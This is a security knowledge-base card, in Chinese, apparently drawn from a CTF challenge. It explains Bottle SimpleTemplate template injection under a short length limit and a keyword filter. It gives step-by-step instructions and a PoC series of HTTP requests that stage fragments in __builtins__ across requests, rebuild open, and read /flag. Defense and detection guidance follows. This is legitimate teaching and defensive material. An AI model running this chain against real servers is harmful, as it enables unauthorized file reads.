---
id: web-python-ssti-bottle-percent-builtins-cross-request-staging
title: Bottle SSTI 长度<25 且禁 open：用 % 行语句分多次请求往 __builtins__ 写名字，跨请求拼出 open/eval 读文件
type: scenario
domain: web
path: web/python/ssti
technique: bottle-ssti-percent-statement-builtins-cross-request-staging
tags:
- ssti
- bottle
- simpletemplate
- python
- length-bypass
- waf-bypass
- builtins
- multi-request
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1027
  verified_at: '2026-12-10T05:10:28+08:00'
  notes: 已对照原文核对出题人已疯：payload长度<25且禁open与反斜杠，%行语句分多次请求写进程级__builtins__字典（x=op、y=en拼出open），%__builtins__[o]=x+y为按原文e(o)与长度限制反推的必要中间步、卡内已注明原文未展示，最终以短名O读文件，均一致；跨请求持久依赖同一worker进程的边界卡内已写明。dedup候选均related/new非同链。原文未标注组件版本，未设affected_versions；未复跑PoC
url: /docs/web/python/ssti/web-python-ssti-bottle-percent-builtins-cross-request-staging/
draft: false
kb_aliases:
- bottle 模板长度限制绕过
- __builtins__ 持久化赋值
- '% 行语句执行 Python'
- 跨请求拼 open
- 分片组装被禁标识符
---

## 一句话结论

Bottle SimpleTemplate 把行首 `%` 开头的行当 Python 语句执行，而模板执行环境中的 `__builtins__` 是进程级 builtins 字典；因此在 `payload` 长度必须 <25 且禁止出现 `open`、反斜杠时，可以分多次请求各写一小段（`%__builtins__['x']='op'`、`%__builtins__['y']='en'`），把碎片持久化进 `__builtins__`，最后用 `{{(x+y)('/flag').read()}}` 或经 `eval` 还原出的 `open` 读取文件——每次请求的 payload 都不含被禁子串，总长度也受控。

## 原理

- **`%` 行语句**：SimpleTemplate 的语法中，行首 `%` 表示该行是 Python 语句（`%if`、`%import`、任意赋值语句）。`bottle.template('hello '+payload)` 会把 `hello ` 当第一行文本，payload 里用 URL 编码换行 `%0A` 起头后接 `%...`，即成为可执行的代码行。
- **`__builtins__` 是进程级字典**：bottle 模板代码经 `exec` 在模板 globals 中执行，Python 会向该 globals 注入 `__builtins__`，其值是 builtins 模块的字典（不是拷贝）。`__builtins__['x']='op'` 是字典项赋值，写入的是进程真正的 builtins 命名空间；之后任何模板/模块按名字查找 `x` 都会命中，且**跨请求持久**（同一 worker 进程内）。
- **长度与关键字双限制的绕过**：路由校验 `len(payload) < 25` 且 `'open' not in payload`。单条 `\n%__builtins__['x']='op'` 恰好 24 字符；`'op'`、`'en'` 分两次写入后，运行时拼接才是 `open`，原始 payload 中永远没有连续的 `open` 子串，也不含被禁的反斜杠。
- **最终读取**：两个碎片都成为 builtin 名字后，`{{(x+y)('/flag').read()}}`（25 字符，超限时改用短名，见 PoC）即可读文件；原文的写法是再写入 `%__builtins__['e']=eval` 与 `%__builtins__['O']=e(o)`，把 `eval('open')` 得到的 `open` 挂在短名 `O` 上，最后 `{{O('/flag').read()}}`。
- **为什么成立**：过滤器只检查单次请求的原文与长度，无法感知进程内 builtins 已被污染；模板语句行又提供了任意 Python 语句执行能力，等价于把一条长 payload 拆成多次「微型写入」再组装。

## 触发条件

- Bottle 应用把用户输入拼进 `template()`（SimpleTemplate SSTI），渲染在服务进程中执行。
- 存在 payload 长度上限（本例 <25）与关键字/字符黑名单（`open`、反斜杠），但未禁 `%` 行语句与 `__builtins__`。
- 同一 worker 进程连续处理多次请求（单进程 dev server，或负载均衡下能命中同一进程）；若多进程则需对每个进程重复投放。
- 目标进程允许读文件（`open`/文件权限可用）。

## 利用步骤

1. 用 `{{7*7}}` 确认表达式求值；提交 `payload=%0A%__builtins__['x']='op'` 观察不报错（模板正常回显 `hello`）。
2. 再提交 `payload=%0A%__builtins__['y']='en'`，随后可用 `{{x+y}}` 或短表达式验证 `open` 已在 builtins 中可解析。
3. 直接用 `{{(x+y)('/flag').read()}}` 读文件；若长度超限，按原文用 `eval` 转存到单字符名：`%__builtins__['e']=eval`、再写入 `o`=`x+y` 后 `%__builtins__['O']=e(o)`，最终 `{{O('/flag').read()}}`。
4. 每步返回 200 且无模板错误即表示该碎片已写入进程 builtins；依次投放后取回文件内容。
5. 若目标为多 worker，先探测同一连接/进程的粘性，重复整套序列到每个进程。

## PoC

```http
# 每行恰好 24 字符（含换行），均不含 "open" 与反斜杠
GET /attack?payload=%0A%__builtins__['x']='op' HTTP/1.1
GET /attack?payload=%0A%__builtins__['y']='en' HTTP/1.1

# 原文的短名链（'e'=eval；'o'=x+y 即 'open'，该行原文未列出但按长度<25可容纳，属必要中间步）
GET /attack?payload=%0A%__builtins__['e']=eval HTTP/1.1
GET /attack?payload=%0A%__builtins__['o']=x+y HTTP/1.1
GET /attack?payload=%0A%__builtins__['O']=e(o) HTTP/1.1

# 读文件（22 字符，符合 <25）
GET /attack?payload={{O('/flag').read()}} HTTP/1.1
```

```text
# 等价的直接拼接（25 字符，若上限严格 <25 需用上面的短名链）
{{(x+y)('/flag').read()}}
```

说明：`%0A` 为 URL 编码换行，保证 `%` 位于行首；`__builtins__['o']=x+y` 一行是按原文 `e(o)` 与长度限制反推的中间步骤，原文未展示但为链路成立所需（`e`=eval 需要参数 `o` 为字符串 `'open'`）。

## 变体与关联

- 长度限制的其它绕法：海象运算符分段、字符串相邻字面量拼接 `'op''en'`、全角/八进制转义，见 [[web-python-ssti-bottle-unicode-octal-walrus-bypass]]；本卡增量是「跨请求持久化 builtins」而非单请求内构造。
- 持久化槽变体：`__builtins__` 之外，可污染模板 defaults/模块级全局（如 `config`、`session`），或把代码写进模板缓存；任何进程内可写命名空间都能当暂存区。
- 关联：Jinja2 侧用 config.update 跨表达式暂存的链见 [[web-python-ssti-jinja2-range-random-char-reconstruct-config-staging]]；无回显写文件/响应头外带的通用思路见 [[web-python-ssti-jinja2-noecho-flag-write-into-source]]。
- 边界：模板引擎禁用 `%` 行语句（或 payload 无法换行）、`__builtins__` 被替换为副本/受限字典、每请求新进程、或长度限制小到连单条赋值都放不下时失效。

## 检测与防御

- **修复**：不要用 `bottle.template()` 拼接用户输入；使用固定模板与转义参数；对输入做长度之外的结构化校验（拒绝 `%` 行、`__builtins__`、`{{`）。
- **加固**：模板渲染放入受限子进程/沙箱并定期重启，避免 builtins 污染跨请求存活；限制 `open`/文件系统访问。
- **检测**：同一路径短时间内多个短 payload 请求，参数以 `%0A%` 开头、包含 `__builtins__[` 或单字符键赋值；随后出现 `{{x+y}}`、`{{O(` 之类的读取请求；进程 builtins 被写入的自定义名字（可在审计钩子中监控 builtins 字典变更）。
